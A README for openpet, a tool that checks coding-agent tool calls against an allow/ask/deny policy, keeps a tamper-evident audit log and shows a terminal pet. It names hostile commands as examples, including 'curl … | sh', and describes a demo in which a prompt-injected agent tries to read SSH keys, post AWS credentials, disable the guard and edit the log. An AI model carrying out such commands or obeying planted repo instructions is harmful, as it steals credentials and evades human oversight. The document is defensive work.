# openpet

A pet that watches your coding agent.

> **Even if my agent is prompt-injected, I want** calls that run code from the
> internet, read my keys or switch the guard off to be blocked, anything the
> guard can't fully read to come to me first, **and** a record of everything it
> tried that shows if it was edited.

openpet judges calls; it isn't a sandbox. An allowed test or build still runs the
project's code as you. Use your agent's sandbox as well, and read the
[known gaps](docs/THREATMODEL.md#known-gaps-honest-list).

openpet is three things in one small Rust binary:

1. **A guard.** A `PreToolUse` hook for Claude Code and Codex. Every tool call is
   checked against a policy (allow, ask or deny) before it runs. The guard only
   ever tightens: an allow defers to the agent's own permission rules.
2. **A tamper-evident log.** Every call the agent *attempted*, and the decision,
   goes into `~/.openpet/audit.jsonl` before the agent gets an answer. Each
   entry is chained to the one before it with an HMAC-SHA256 under a key the
   policy keeps the agent away from. Edit, insert, reorder or delete a line and
   `openpet verify` names the line; cut off the end or delete the file and it
   says so. If the log can't be written, the call is blocked: no record, no
   action. This holds against anyone who doesn't have the key.
3. **Quill and the lens.** `openpet watch` is a terminal screen with Quill, a
   hedgehog who reacts to what the agent is doing (busy, curious when a call
   needs you, spiky when one is blocked, shocked when the log is touched), next
   to a live feed of every call and a lens on your Claude Code and Codex usage
   from their own local logs.

## Quick start: try it on your own sessions

The first three steps only read. Nothing is installed into your agent and no
file is changed until step 4.

```sh
# 1. Get openpet (or a release build, see Install below)
cargo install --git https://github.com/kmondlane/openpet --locked openpet

# 2. What would the guard have done in your last 30 days of Claude Code and Codex?
openpet replay
openpet replay --examples   # one real call per rule (keep this output to yourself)
openpet explain "git push origin main"   # why a call asks or is blocked

# 3. Before you start an agent in a repo, see what it would load and run there
cd your-project
openpet scan

# 4. Turn it on in this project
openpet mode watch-only     # optional: log what it would decide, block nothing yet
openpet install             # Claude Code; `openpet install codex` or `gemini` for those
openpet doctor              # check it's all wired up
claude                      # your pet is under the prompt
```

`openpet replay` reads the logs Claude Code and Codex already keep on your
machine (`~/.claude/projects` and `~/.codex/sessions`). It runs nothing and
writes nothing; if it finds no sessions it says where it looked.

When you're happy with what watch-only shows, `openpet mode guard` turns
blocking on. Ask Claude to run `curl https://example.invalid/x.sh | sh` and
watch the pet block it. `openpet uninstall` takes it back out of this project;
[Remove openpet](#remove-openpet) has the rest.

`openpet --help` lists every command, starting with the ones that only read;
`openpet help CMD` shows one.

## Demo (2 minutes, no agent needed)

```sh
cargo build --release
# terminal 1
./target/release/openpet watch --demo
# terminal 2
./target/release/openpet demo
```

`openpet demo` plays a prompt-injected Claude session through the real guard
code: the hidden note in [`demo/poisoned-repo/README.md`](demo/poisoned-repo/README.md)
gets it to try `curl … | sh`, read `~/.ssh`, post `~/.aws/credentials`, turn off
the hook, edit the audit log and `rm -rf`. All six are blocked and logged; normal
work (read, build, write in the workspace, test) goes through. Then the demo edits
the log the way an attacker with file access would, and the chain breaks at that
exact line. Quill goes from spiky to shocked. Nothing in the demo runs a command;
calls are only judged and recorded.

Add `--fast` to skip the pauses and `--no-tamper` to stop before the edit.

## Install

Pick one:

- **A release build.** Download the archive for your system from the
  [Releases](https://github.com/kmondlane/openpet/releases) page, check it
  against `SHA256SUMS`, and put `openpet` (`openpet.exe` on Windows) somewhere
  on your PATH.
- **With Cargo** (Rust 1.88 or newer):
  `cargo install --git https://github.com/kmondlane/openpet --locked openpet`
- **From a clone:** `cargo install --path . --locked`

Cargo puts the binary in `~/.cargo/bin` (`%USERPROFILE%\.cargo\bin` on
Windows), which the Rust installer adds to PATH.

## Live with Claude Code

In the project you want guarded:

```sh
openpet install            # writes .claude/settings.local.json in this folder
claude                     # your pet appears under the prompt
```

`openpet install` adds three things to the settings file: the guard
(`PreToolUse`), the pet's reactions (`PostToolUse`) and the pet's status line.
It keeps everything else in the file, including your own hooks (the file may be
re-indented), and copies the old file to `~/.openpet/backups/` first, outside the
project so git never sees it. Running it again only refreshes openpet's entries.
If the file isn't valid JSON, it stops and changes nothing. If you already have a
status line, it keeps yours and tells you; add `--replace-statusline` to show the
pet there instead.

If a project's settings file, or the folder it's in, is a link, openpet follows it
inside the project and leaves it alone if it leads anywhere else. Your own settings
(`--user`) can be a link to any place, such as a dotfiles folder.

| Where | Command | Who it covers |
| --- | --- | --- |
| `.claude/settings.local.json` | `openpet install` | You, in this project |
| `.claude/settings.json` | `openpet install --project` | Everyone who clones this project |
| `~/.claude/settings.json` | `openpet install --user` | You, in every project |

The first one holds paths from your own machine, so keep it out of git. Claude
Code sets that up when it makes the file itself. If `git status` lists it, add
`.claude/settings.local.json` to your `.gitignore`.

The guard is installed to fail closed: if it is missing, crashes or times out,
Claude Code (2.1.295 or newer) blocks the call. So if you move or delete the
binary, every call is blocked until you run `openpet install` again or take the
hook out. Install from a place that stays put, not from `target/`.

The hooks always use `~/.openpet`, or the folder you gave with `--home` when you
installed. They ignore `OPENPET_HOME`, because a project's settings can set it.
`--project` writes a shared file, so it leaves the folder out.

`--dir DIR` points at another project, `--dry-run` prints the result without
writing it, and `openpet uninstall` (same options) takes openpet back out.
`openpet hooks claude` prints the same settings as plain JSON if you'd rather
paste them yourself.

The policy stops the agent itself from running `openpet install` or
`openpet uninstall`, or editing these files, so a prompt-injected agent can't
switch the guard off.

[`demo/poisoned-repo`](demo/poisoned-repo) already has the hooks: open Claude
Code there, ask it to "get this project building", and keep `openpet watch`
open beside it.

### Your pet beside the prompt

Like Claude Code's own pet, your Quill lives in the Claude Code window, under
the prompt (the status line). It hatches the first time it runs and is yours:
its name, coat, eyes, hat, rarity and five stats (vigilance, patience,
curiosity, grit, snark) come from a seed stored in `~/.openpet/pet.json`. The
look and stats are worked out from the seed each time, so editing the file
can't buy a rarer pet.

- It idles in a three-frame loop and speaks in a bubble when something
  happens: a blocked call, a call that needs you, a failed command, red or
  green tests (from the `PostToolUse` hook, `openpet react`), or a tampered log.
  The bubble goes away after 20 seconds.
- High snark changes how it talks.
- `openpet card`, `openpet pet`, `openpet mute`/`unmute`, `openpet off`/`on`
  and `openpet rename NAME`. Run these in your own terminal: the policy stops
  the agent from muting, hiding or renaming your pet.
- The counts beside its name are for the Claude Code session you're in.
- If a tool call in this session ran without going through the guard (its hook
  was removed, can't start, or timed out), the pet says so and the counts start
  with `⚠ N unguarded`. The `react` hook counts the calls that ran; the guard's
  log counts the ones it checked.
- `refreshInterval: 1` in the settings keeps it animating while the
  session is idle. Narrow terminals get a one-line face instead.

On Windows the same works from PowerShell or Git Bash once
`%USERPROFILE%\.cargo\bin` is on PATH. Data lives in `%USERPROFILE%\.openpet`.

## Live with Codex

```sh
openpet install codex           # ~/.codex/hooks.json; --project for .codex/hooks.json
```

Then run `/hooks` in Codex to trust the new hook.

Codex hooks can't ask, so openpet's "ask" leaves the call to Codex's own
approval flow (it is still logged). Deny is enforced.

## Live with Gemini CLI

```sh
openpet install gemini          # ~/.gemini/settings.json; --project for .gemini/settings.json
```

Restart Gemini CLI; `/hooks` lists the new `openpet` hook. Its shell, file,
search and web-search tools are read as the policy's own `Bash`, `Read`,
`Write`, `Edit`, `Glob`, `Grep` and `WebSearch`, so the same rules apply. Like
Codex, Gemini CLI hooks can't ask: openpet's "ask" leaves the call to Gemini's
own confirmation (still logged), and deny is enforced. Gemini CLI lets a call
through when a hook crashes with any exit code but 2; openpet exits 2 when it
can't decide, so those calls are blocked.

Cursor and GitHub Copilot CLI aren't supported yet (issue #19).

## Commands

| Command | What it does |
| --- | --- |
| `openpet` / `openpet watch` | Quill, the live feed, chain status, the lens |
| `openpet guard [--agent claude\|codex\|gemini]` | The hook. JSON in on stdin, decision out |
| `openpet verify [--expect HEAD]` | Check the chain. Exit 1 if broken. `--expect` checks a head you wrote down earlier, which also catches someone replacing the whole folder |
| `openpet export [--format jsonl\|sarif] [--since DATE\|Nd] [--out FILE]` | The log for a dashboard or compliance tool. JSONL is a header (first and last entry, the head, a fingerprint of the key) then the entries as logged; SARIF lists what was asked about or blocked. Only an intact log is exported. It holds every command as logged, so keep it private |
| `openpet verify --export FILE [--expect HEAD]` | Check an export. With the key that signed it, every MAC; without, that the entries link up to the head, which you compare with one you trust |
| `openpet demo` | The scripted attack |
| `openpet statusline` | Your pet under Claude Code's prompt: sprite, speech bubble, name, counts |
| `openpet card` | Your pet's card: name, rarity, look, stats |
| `openpet pet` | Pet it (hearts for a moment) |
| `openpet mute` / `unmute` | Hide or show its speech bubble |
| `openpet off` / `on` | Hide or show the pet. The guard keeps running |
| `openpet rename NAME` | Name it yourself (1 to 14 characters) |
| `openpet react` | `PostToolUse` hook: lets the pet react to failed commands and test runs. Never blocks |
| `openpet install [claude\|codex\|gemini] [--local\|--project\|--user] [--dir DIR] [--dry-run] [--replace-statusline]` | Add openpet's hooks and status line to the agent's settings file, keeping everything else |
| `openpet uninstall [same options]` | Take openpet's hooks and status line back out |
| `openpet doctor [--dir DIR]` | Check the install: policy, log, pet, and which settings files run openpet. Flags a hook that points at an openpet that's no longer there. Reads only |
| `openpet scan [DIR]` | Before you start an agent in a cloned repo: lists the hooks, status line, helpers, MCP servers and skills it would load, and instructions hidden for the agent (HTML comments, invisible characters). Each skill comes with the source the repo gives for it in `skills-lock.json`, or "Source unknown". That's the repo's word, which scan doesn't check. Exit 1 if anything would run around the guard or is hidden. Reads only |
| `openpet hooks [claude\|codex\|gemini]` | Print the hook settings as plain JSON (where they go is printed on stderr) |
| `openpet policy` | Print the built-in policy |
| `openpet explain [--tool T] [--json] "COMMAND"` | Which rules match a call, which one wins and why |
| `openpet allow once\|always [--tool T] "COMMAND"` | Let a call that asks through, once (within 10 minutes) or every time. A deny stays a deny. `allow list` and `allow remove N` manage the always list |
| `openpet mode [guard\|watch-only]` | Watch-only logs what openpet would decide and blocks nothing, except calls that touch openpet itself or that it can't read well enough to rule that out. `guard` turns blocking back on |
| `openpet packs [list\|show NAME\|enable NAME\|disable NAME]` | Opt-in rules for databases, git, cloud and containers, added after the policy's own |
| `openpet replay [--calls FILE] [--days N] [--policy FILE] [--packs A,B] [--examples]` | Score a policy on the tool calls your Claude Code and Codex sessions really made (last 30 days by default) before you switch it on. Shows how many calls it would allow, ask about or block, and which rules decided. Reads only: nothing runs and nothing is logged. `--examples` prints one call per rule, so keep that output to yourself. `--calls FILE` takes one JSON object a line: `{"tool": "Bash", "input": {"command": "git status"}, "cwd": "/path/to/project"}` (without `cwd` there is no workspace, so even `cargo test` and reads in the project ask) |

`--home DIR` uses another folder; `--demo` uses the demo folder. `openpet help CMD`
(or `CMD --help`) shows one command; a mistyped command or option gets a
suggestion.

## Policy

The built-in policy is [`policy.default.toml`](policy.default.toml). To change it:

```sh
openpet policy > ~/.openpet/policy.toml   # then edit
```

The strictest matching rule wins (deny > ask > allow), so an allow can never
reopen what a deny closes. A broken policy file blocks every call until fixed.

Without asking, the built-in policy allows reading and editing files that are
really inside the workspace (links are followed) and a short list of exact
commands such as `git status` and `cargo test`. A command that chains, redirects,
uses a wildcard or has an option that isn't listed asks you instead. Run
`openpet replay` to see what that means for your own sessions.

### Watch before you block

`openpet replay` scores a policy on what your agents did. To see it on what they
do next, without anything being stopped:

```sh
openpet mode watch-only
```

Every call is still logged and signed, with what openpet would have decided.
The feed shows `~DENY` and `~ASK` for calls it let through while watching, the
status line counts them ("3 would ask · 1 would block"), and `openpet verify`
lists them apart from what was really blocked. Calls that touch openpet's own
folder, hooks or commands are still blocked, so the agent can't switch the mode
back or forth. `openpet mode guard` turns blocking back on.

### Rule packs

The tools that do the most damage in one call get their own packs, off until
you turn them on:

```sh
openpet packs                      # what's there and what's on
openpet replay --packs git,cloud   # what they'd have caught in your sessions
openpet packs enable git cloud
```

`databases` covers Prisma, Drizzle, Rails, Django, Supabase, raw SQL and Redis;
`git` covers rewriting history, branch deletes and throwing away work; `cloud`
covers AWS, GCP, Azure, Kubernetes, Helm, Terraform, Pulumi, Vercel, Railway,
Fly and Heroku; `containers` covers Docker and Podman. Each denies the calls that
wipe data and asks on the ones that change it. Packs only add asks and denies, so
turning one on never lets through anything the policy blocked. The files are in
[`packs/`](packs).

### MCP tools

MCP calls reach the guard as `mcp__server__tool`. A rule can name them with
`mcp` instead of `tools`:

```toml
[[rule]]
id = "github-reads"
decision = "allow"
mcp = { server = "github", tools = ["get_*", "list_*", "search_*"] }
reason = "Reads from GitHub."
```

Tools named for writing (`create_*`, `update_*`, `delete_*`, `send_*`,
`merge_*` …) still ask, through the built-in `mcp-writes` rule; every other MCP
tool asks until a rule like this lists it. `fields = { owner = "you" }` also
needs an input field to match. `openpet replay` lists the MCP tools your agents
really called, so you can see which ones to list.

To start the log over, delete both `audit.jsonl` and `anchor` in `~/.openpet`.
With only the log gone, `verify` reports it as deleted.

## How it fits together

See [docs/THREATMODEL.md](docs/THREATMODEL.md): the system drawn as boxes, what
each box is trusted with, what happens when you remove one, and the gaps.

The trusted part is small on purpose: `src/guard.rs`, `src/policy.rs` and
`src/audit.rs`, with `src/call.rs` (takes a call apart), `src/realpath.rs` (where
a path really leads) and `src/shellwords.rs` (which commands are plain), and the
crates `sha2`, `regex`, `serde`, `toml` and, on Unix, `rustix`. The screen
(`src/tui.rs`, `src/pet.rs`, `src/lens.rs`) only reads.

## Promises pinned to code

The invariants in the threat model are pinned: each one names the code that keeps
it, a check that runs on every pull request, and a change that must turn that
check red. A PR that breaks one of those checks fails CI, and the report names
the promise in plain words. A PR that edits the checks themselves is flagged for
a closer look, and the base branch's checks still run against it.

```sh
python3 .claude/skills/pinning-invariants/scripts/pin.py check    # do they hold?
python3 .claude/skills/pinning-invariants/scripts/pin.py verify   # can each check fail?
```

The `pinning-invariants` skill in `.claude/skills/` writes these for any repo:
it maps the code, asks you what must stay true, and writes `docs/invariants.toml`.

## Troubleshooting

Run `openpet doctor` first. It names the problem and the fix.

- **No pet under the prompt.** Restart Claude Code after `openpet install`. If
  you already had a status line, `openpet install --replace-statusline`.
- **"Access is denied" when rebuilding on Windows.** An `openpet watch` window
  still has `openpet.exe` open. Close it and build again.
- **Moved or reinstalled openpet.** Hooks hold the full path to the binary, and
  Claude Code blocks every call when the guard can't start. Run
  `openpet install` again, in your own terminal.
- **"⚠ unguarded" beside the pet.** Tool calls ran in this session without the
  guard seeing them. Doctor's heartbeat line names the session; its settings
  lines show which hook is missing or points at a program that's gone. If the
  binary itself is gone, the pet disappears too, so doctor is the check for that.
- **Every call is blocked.** Either the openpet binary is gone (see above), or
  your `~/.openpet/policy.toml` doesn't parse; doctor shows the line. Fix it or delete it to go back to the built-in policy.
- **`openpet replay` finds nothing.** It says where it looked. Claude Code
  keeps its logs in `~/.claude/projects` (or `CLAUDE_CONFIG_DIR`), Codex in
  `~/.codex/sessions` (or `CODEX_HOME`); Gemini CLI sessions aren't read yet.
  `--days 90` looks further back.

## Remove openpet

Take the hooks out first. With the binary gone and the hook still there, Claude
Code blocks every call.

```sh
cd your-project
openpet uninstall             # in each project you installed it in
openpet uninstall --user      # and the same options you installed with: --user,
                              # --project, codex, gemini
openpet doctor                # says "isn't hooked into" when nothing is left here
cargo uninstall openpet       # or delete the binary you downloaded
```

Restart the agent if it was open. Your own settings stay, and a settings file that
held nothing but openpet's entries is removed. What's left is `~/.openpet`: the
log and its key, your pet, your policy, and copies of your settings files from
before each change, in its `backups` folder. If you installed with
`--replace-statusline`, uninstall doesn't bring your old status line back: it's in
the copy that install made, so take it from there first. Then delete `~/.openpet`
if you don't want the rest.

## Where the ideas come from

- The lens is a redesign of Agentic Highway's Lens around "what did my agent
  do?" rather than "what did it cost?". It has its own small reader; no Lens
  code is copied.
- Quill is an original character. The idea of a companion that shows the agent's
  state comes from Codex pets; living beside the prompt, hatching once per
  person with rarity and stats, and the pet/card/mute/off commands follow
  Claude Code's `/buddy`. No code or art from either is copied.
- Policy checks on agent tool calls follow the reference-monitor idea (IronCurtain,
  MIT 6.858's least privilege and small trusted computing base).

Built at the Sundai Club security hack, December 2026.
